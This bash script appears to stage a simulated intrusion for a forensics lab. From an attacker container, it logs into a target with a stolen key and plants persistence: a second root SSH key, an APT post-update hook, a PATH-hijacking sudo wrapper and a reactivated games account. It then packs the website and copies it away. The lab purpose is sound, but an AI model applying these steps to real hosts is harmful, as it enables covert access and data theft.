#!/bin/bash
# Runs in the attacker container. The hook only writes a line to the system log,
# the sudo wrapper only calls the real sudo, and the stolen data is the lab website.
set -eu
. /lab/lib/guard.sh 2>/dev/null || { echo "REFUSED: runs only inside the hosttrace lab" >&2; exit 97; }
ssh-keygen -q -t ed25519 -N '' -C 'root@crm01' -f /root/second; PUB=$(cat /root/second.pub)
truth "login as lena from $ATTACKER_IP with the contractor's key"
session "$ATTACKER_IP" -i /root/.ssh/stolen_key "lena@$TARGET_IP" <<CMDS
w
sudo mkdir -p /etc/ssh/keys.d
echo '$PUB' | sudo tee /etc/ssh/keys.d/root
echo 'AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys.d/%u' | sudo tee /etc/ssh/sshd_config.d/60-keys.conf
sudo pkill -HUP -o -x sshd
printf '#!/bin/sh\nlogger -t apt-cache refreshed\n' | sudo tee /usr/local/lib/apt-cache-refresh
sudo chmod 755 /usr/local/lib/apt-cache-refresh
echo 'APT::Update::Post-Invoke {"/usr/local/lib/apt-cache-refresh";};' | sudo tee /etc/apt/apt.conf.d/95cache-refresh
mkdir -p ~/.local/bin
printf '#!/bin/sh\nexec /usr/bin/sudo "\$@"\n' > ~/.local/bin/sudo
chmod 755 ~/.local/bin/sudo
echo 'export PATH=\$HOME/.local/bin:\$PATH' >> ~/.bashrc
sudo usermod -s /bin/bash games
echo 'games:$LAB_WEAK_PASSWORD' | sudo chpasswd
exit
CMDS
truth "key, package manager hook, sudo wrapper and games account in place"
sleep 2
truth "login as root from $ATTACKER_IP2 with the second key"
session "$ATTACKER_IP2" -i /root/second "root@$TARGET_IP" <<'CMDS'
tar czf /var/tmp/.fonts.tgz /var/www/html
exit
CMDS
ssh -b "$ATTACKER_IP2" "${SSH_OPTS[@]}" -i /root/second "root@$TARGET_IP" cat /var/tmp/.fonts.tgz > /root/loot.tgz
truth "website packed up and copied away"
